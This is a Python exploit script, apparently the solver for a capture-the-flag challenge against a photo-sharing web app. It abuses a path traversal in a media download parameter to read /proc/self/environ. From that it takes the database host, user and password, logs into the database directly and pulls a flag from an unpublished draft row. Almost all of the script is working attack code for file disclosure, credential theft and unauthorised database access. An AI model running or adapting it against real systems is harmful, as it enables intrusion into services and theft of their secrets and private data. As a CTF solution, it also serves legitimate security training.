#!/usr/bin/env python3

import json
import re
import sys
from pathlib import Path

import pymysql
import requests


TRAVERSAL = '../../../../../../'
FLAG_RE = re.compile(r'FLAG\{[^}]+\}')


def load_config() -> str:
    config_path = Path(sys.argv[1]) if len(sys.argv) > 1 else Path(__file__).with_name('config.json')
    with config_path.open('r', encoding='utf-8') as handle:
        return json.load(handle)['base_url']


def discover_public_slug(base_url: str) -> str:
    response = requests.get(f'{base_url}/photos', timeout=10)
    response.raise_for_status()
    match = re.search(r'href="/photos/([a-z0-9-]+)"', response.text)
    if not match:
        raise ValueError('public photo slug not found')
    return match.group(1)


def fetch_environ(base_url: str, slug: str) -> str:
    response = requests.get(
        f'{base_url}/media/{slug}/original',
        params={'name': f'{TRAVERSAL}proc/self/environ'},
        timeout=10,
    )
    response.raise_for_status()
    return response.content.decode('utf-8', errors='ignore').replace('\x00', '\n')


def read_env_var(source: str, name: str) -> str:
    match = re.search(rf'^{re.escape(name)}=(.+)$', source, re.MULTILINE)
    if not match:
        raise ValueError(f'missing {name}')
    return match.group(1)


def discover_revision_target(cursor) -> tuple[str, str]:
    cursor.execute('SHOW TABLES')
    tables = [row[0] for row in cursor.fetchall()]
    candidates = []

    for table_name in tables:
        cursor.execute(f'SHOW COLUMNS FROM `{table_name}`')
        columns = [row[0] for row in cursor.fetchall()]
        has_publish_flag = 'is_published' in columns
        body_column = next((name for name in ('body_html', 'body', 'content_html', 'content') if name in columns), None)
        if has_publish_flag and body_column:
            candidates.append((table_name, body_column))

    if not candidates:
        raise ValueError('no draft-like content table found')

    preferred = next((candidate for candidate in candidates if 'draft' in candidate[0]), None)
    return preferred or candidates[0]


def main() -> int:
    base_url = load_config()
    try:
        public_slug = discover_public_slug(base_url)

        env_source = fetch_environ(base_url, public_slug)
        host = read_env_var(env_source, 'DATABASE_HOST')
        port = int(read_env_var(env_source, 'DATABASE_PORT'))
        database = read_env_var(env_source, 'DATABASE_NAME')
        user = read_env_var(env_source, 'DATABASE_USER')
        password = read_env_var(env_source, 'DATABASE_PASSWORD')

        connection = pymysql.connect(
            host=host,
            port=port,
            user=user,
            password=password,
            database=database,
            charset='utf8mb4',
            cursorclass=pymysql.cursors.Cursor,
            connect_timeout=10,
        )
        try:
            with connection.cursor() as cursor:
                table_name, body_column = discover_revision_target(cursor)
                cursor.execute(
                    f'SELECT `{body_column}` FROM `{table_name}` WHERE is_published = 0 ORDER BY updated_at DESC LIMIT 1'
                )
                row = cursor.fetchone()
        finally:
            connection.close()

        if not row:
            raise ValueError('unpublished revision not found')

        match = FLAG_RE.search(row[0])
        if not match:
            raise ValueError('flag not found in unpublished body')

        print(match.group(0))
        return 0
    except (requests.RequestException, pymysql.MySQLError, ValueError) as error:
        print(error, file=sys.stderr)
        return 1


if __name__ == '__main__':
    raise SystemExit(main())
